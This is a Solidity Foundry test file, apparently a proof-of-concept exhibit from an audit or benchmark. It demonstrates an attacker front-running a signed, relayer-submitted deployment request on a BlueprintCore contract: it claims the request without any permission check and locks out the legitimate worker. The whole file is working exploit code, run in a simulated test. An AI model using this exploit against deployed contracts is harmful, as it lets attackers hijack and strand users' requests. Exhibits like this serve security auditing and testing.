// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    address constant RELAYER = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC7E);
    address constant LEGIT_WORKER = address(0x51515151);
    uint256 constant VICTIM_PK = 0xB0B;

    string constant PROPOSAL = "cHJvcG9zYWwtYmFzZTY0";
    string constant URL = "https://app.crestal.network";

    // Victim signs a deployment request; relayer submits it via the gasless (sig) entry point.
    function _makeSignedRequest(bytes32 pid) private returns (bytes32 requestID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(RELAYER);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, PROPOSAL, URL, sig);
        return blueprint.getLatestDeploymentRequestID(vm.addr(VICTIM_PK));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // ---- Before attack: legitimate worker can claim a signed deployment request ----
        bytes32 pidA = keccak256("victim-project-before");
        bytes32 ridA = _makeSignedRequest(pidA);

        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, ridA))
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit worker could not claim before attack");

        // ---- Attack: victim signs a new request, relayer submits it, attacker front-runs and claims ----
        bytes32 pidB = keccak256("victim-project-after");
        bytes32 ridB = _makeSignedRequest(pidB);

        // Attacker worker claims the freshly created request (no permission/limit checks)
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, ridB);

        // Request is now permanently bound to the malicious worker
        assertEq(
            blueprint.requestDeploymentStatus(ridB).deployWorkerAddr,
            ATTACKER,
            "attacker did not bind the request"
        );

        // Attacker never submits proof; legitimate worker cannot take over the request
        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, ridB))
        );
        vm.stopPrank();
        assertFalse(okAfter, "legit worker could still claim after attacker bound the request");
    }
}
